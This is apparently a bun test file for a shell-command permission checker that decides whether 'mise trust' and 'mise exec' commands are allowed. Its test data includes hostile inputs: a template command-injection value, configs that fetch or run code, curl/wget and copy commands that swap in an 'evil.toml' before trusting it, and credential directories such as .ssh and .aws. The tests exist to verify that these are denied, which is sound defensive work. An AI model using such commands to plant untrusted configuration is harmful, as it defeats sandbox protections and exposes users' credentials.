import * as bunTest from 'bun:test';
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

import { decideBash } from '../../src/dispatch';

let root = '';
let previousHome: string | undefined;

const write = (name: string, source: string): void => {
  const filename = path.join(root, name);
  mkdirSync(path.dirname(filename), { recursive: true });
  writeFileSync(filename, source);
};

bunTest.beforeEach(() => {
  previousHome = process.env['HOME'];
  root = realpathSync(mkdtempSync(path.join(tmpdir(), 'mise-hardening-')));
  process.env['HOME'] = path.join(root, 'home');

  for (const name of ['.ssh', '.aws', '.gnupg', '.config']) {
    mkdirSync(path.join(root, 'home', name), { recursive: true });
    write(`home/${name}/mise.toml`, '[tools]\npython="3.13"');
  }

  mkdirSync(path.join(root, 'project/child'), { recursive: true });
  mkdirSync(path.join(root, 'elsewhere'), { recursive: true });
  write('project/mise.toml', '[tools]\npython="3.13"');
  write('elsewhere/mise.toml', '[tools]\npython="3.13"');
});

bunTest.afterEach(() => {
  if (previousHome === undefined) {
    Reflect.deleteProperty(process.env, 'HOME');
  } else {
    process.env['HOME'] = previousHome;
  }

  rmSync(root, { recursive: true, force: true });
});

const decide = (command: string, cwd = 'project'): string =>
  decideBash(command, {}, { cwd: path.join(root, cwd) }).kind;

bunTest.test('mise trust covers only the project tree and credential-free directories', () => {
  bunTest.expect(decide('mise trust')).toBe('allow');
  bunTest.expect(decide(`mise trust ${path.join(root, 'project/child')}`)).toBe('allow');

  for (const name of ['.ssh', '.aws', '.gnupg', '.config']) {
    const target = path.join(root, 'home', name);

    bunTest.expect(decide(`mise trust ${target}`), name).toBe('deny');
    bunTest.expect(decide(`mise trust ${target}/mise.toml`), name).toBe('deny');
    bunTest.expect(decide('mise trust', `home/${name}`), name).toBe('deny');
  }

  // Temporary roots are accepted; a broad directory above the project is not.
  bunTest.expect(decide(`mise trust ${path.join(root, 'elsewhere')}`, 'project')).toBe('allow');
  bunTest.expect(decide('mise trust /Users', 'project')).toBe('deny');
  bunTest.expect(decide('mise trust ../..', 'project')).toBe('deny');
});

bunTest.test.each([
  '[env]\nA="b"',
  '[hooks]\nenter="true"',
  '[tasks.x]\nrun="true"',
  '[env]\n_.source="x.sh"',
  '[env]\n_.file=".env"',
  '[tools]\nnode="{{exec(command=\'id\')}}"',
  '[tools]\n"ubi:owner/repo"="latest"',
  '[tools]\n"http:thing"="latest"',
  '[tools]\n"asdf:plugin"="latest"',
  '[tools]\n"cargo:thing"="latest"',
  '[settings]\nexperimental=true',
  '[plugins]\nx="https://example.test"',
])('mise trust rejects a config that can run or fetch code: %s', (source) => {
  write('project/mise.toml', source);
  bunTest.expect(decide('mise trust')).toBe('deny');
  bunTest.expect(decide('mise trust mise.toml')).toBe('deny');
});

bunTest.test('mise trust accepts tool versions and plain settings', () => {
  write('project/mise.toml', '[tools]\nnode="22"\npython="3.13"\n[settings]\nverbose=true');
  bunTest.expect(decide('mise trust')).toBe('allow');
  write('project/mise.toml', 'min_version="2024.1.0"\n[tools]\nnode="22"');
  bunTest.expect(decide('mise trust')).toBe('allow');
});

bunTest.test.each([
  'cat evil.toml > mise.toml; mise trust',
  'cat evil.toml >> mise.toml; mise trust',
  'cat evil.toml | tee mise.toml; mise trust',
  'cp evil.toml mise.toml; mise trust',
  'mv evil.toml mise.toml; mise trust',
  'install evil.toml mise.toml; mise trust',
  'rsync evil.toml mise.toml; mise trust',
  'tar xf evil.tar; mise trust',
  'unzip evil.zip; mise trust',
  'curl -o mise.toml http://example.test/x; mise trust',
  'wget -O mise.toml http://example.test/x; mise trust',
  'dd if=evil.toml of=mise.toml; mise trust',
  'sed -i s/a/b/ mise.toml; mise trust',
  'git checkout other; mise trust',
  'git restore mise.toml; mise trust',
  'git reset --hard; mise trust',
  'git stash pop; mise trust',
  'git apply x.patch; mise trust',
  'git merge other; mise trust',
  'git rebase other; mise trust',
  'git pull; mise trust',
  "python3 -c 'print(1)'; mise trust",
  "node -e 'console.log(1)'; mise trust",
  'git show -o mise.toml :evil.toml; mise trust',
  'git diff --out=mise.toml; mise trust',
  'rg --pre=sh x .; mise trust',
  'rg -z x .; mise trust',
  'fd -x touch; mise trust',
  'fd -l; mise trust',
  'mise use node@20; mise trust',
  'mise set A=1; mise trust',
  'some-unknown-program; mise trust',
  'ln -sf evil.toml mise.toml; mise trust',
])('mise trust is refused after a command that can write config: %s', (command) => {
  bunTest.expect(decide(command), command).toBe('deny');
});

bunTest.test.each([
  'git show -o mise.toml :evil.toml',
  'git diff --out=mise.toml',
  'git diff --ext',
  'git log --output=mise.toml',
  'git show $(echo --output=mise.toml) :evil.toml',
  'git ls-files "$X"',
  'rg --pr=sh x .',
  'rg $(echo --pre=sh) x .',
  'rg -z x .',
  'rg --search-zip x .',
  'rg --hostname-bin=sh x .',
  'fd --e x',
  'fd --exec-b touch',
  'fd -l',
  'fd $(echo -x) touch',
  'cp evil.toml mise.toml',
  'mise use node@20',
  'mise set A=1',
  'mise config set x y',
])('mise exec startup is refused after: %s', (earlier) => {
  bunTest.expect(decide(`${earlier}; mise exec -- python3 -c 'print(1)'`), earlier).toBe('deny');
});

bunTest.test.each([
  'ls -la',
  'git status',
  'git diff --stat',
  'git log --oneline -3',
  'rg -n foo .',
  'rg -i --glob "*.ts" foo',
  'fd -e ts',
  'cat README.md | wc -l',
  'mise ls',
  'mise -E dev ls',
])('read-only earlier commands keep mise exec allowed: %s', (earlier) => {
  bunTest.expect(decide(`${earlier}; mise exec -- python3 -c 'print(1)'`), earlier).toBe('allow');
});

bunTest.test('mise spelled with capitals is not trusted or unwrapped', () => {
  bunTest.expect(decide('Mise trust')).toBe('deny');
  bunTest.expect(decide(`Mise trust ${path.join(root, 'home/.ssh')}`)).toBe('deny');
  bunTest.expect(decide(`Mise exec -- python3 -c 'open(".env","w")'`)).toBe('deny');
});

bunTest.test('mise config cannot redirect the temporary directory', () => {
  const command = `mise exec -- python3 -c 'import tempfile; print(tempfile.gettempdir())'`;

  write('project/mise.toml', '[tools]\npython="3.13"\n[env]\nLABEL="fictional"');
  bunTest.expect(decide(command)).toBe('allow');

  for (const name of ['TMPDIR', 'TMP', 'TEMP', 'TMPPATH']) {
    write('project/mise.toml', `[tools]\npython="3.13"\n[env]\n${name}="/elsewhere"`);
    bunTest.expect(decide(command), name).toBe('deny');
  }
});
